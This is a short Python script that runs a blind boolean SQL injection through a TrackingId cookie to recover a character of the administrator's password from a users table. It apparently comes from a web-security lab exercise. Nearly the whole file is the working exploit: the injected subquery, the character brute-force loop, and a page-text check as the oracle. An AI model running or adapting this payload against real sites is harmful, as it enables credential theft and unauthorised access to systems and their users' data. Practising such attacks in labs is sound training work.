import requests



# INPUTS: from .env; or you can just set them directly here
import os
from dotenv import load_dotenv
load_dotenv()
url = os.getenv("URL")
init_tracking_id = os.getenv("TRACKING_ID")



# LOGICS

# get letters to be tested
alphabet = ['a']
for i in range(25):
    alphabet.append(chr(ord(alphabet[i])+1))
numbers = ['0', '1', '2', '3', '4', '5', '6', '7', '8', '9']
test_letters_list = alphabet + numbers

# test letter by letter
# TODO: optimize
for letter in test_letters_list:
    print(f"Testing {letter}...")

    cookies = {
        "TrackingId": f"{init_tracking_id}' AND (SELECT SUBSTRING(password,2,1) FROM users WHERE username='administrator')='{letter}", # injected statement
    }

    headers = {
        "Host": f"{url[8:]}",
        "Referer": f"{url}/login",
    }

    response = requests.get(
        url,
        headers=headers,
        cookies=cookies
    )

    ans = []
    if "Welcome back!" in response.text: # CONDITION: you know "Welcome back!" will appear in the site if the injected statement is true
        ans.append(letter)
        break
print("".join(ans))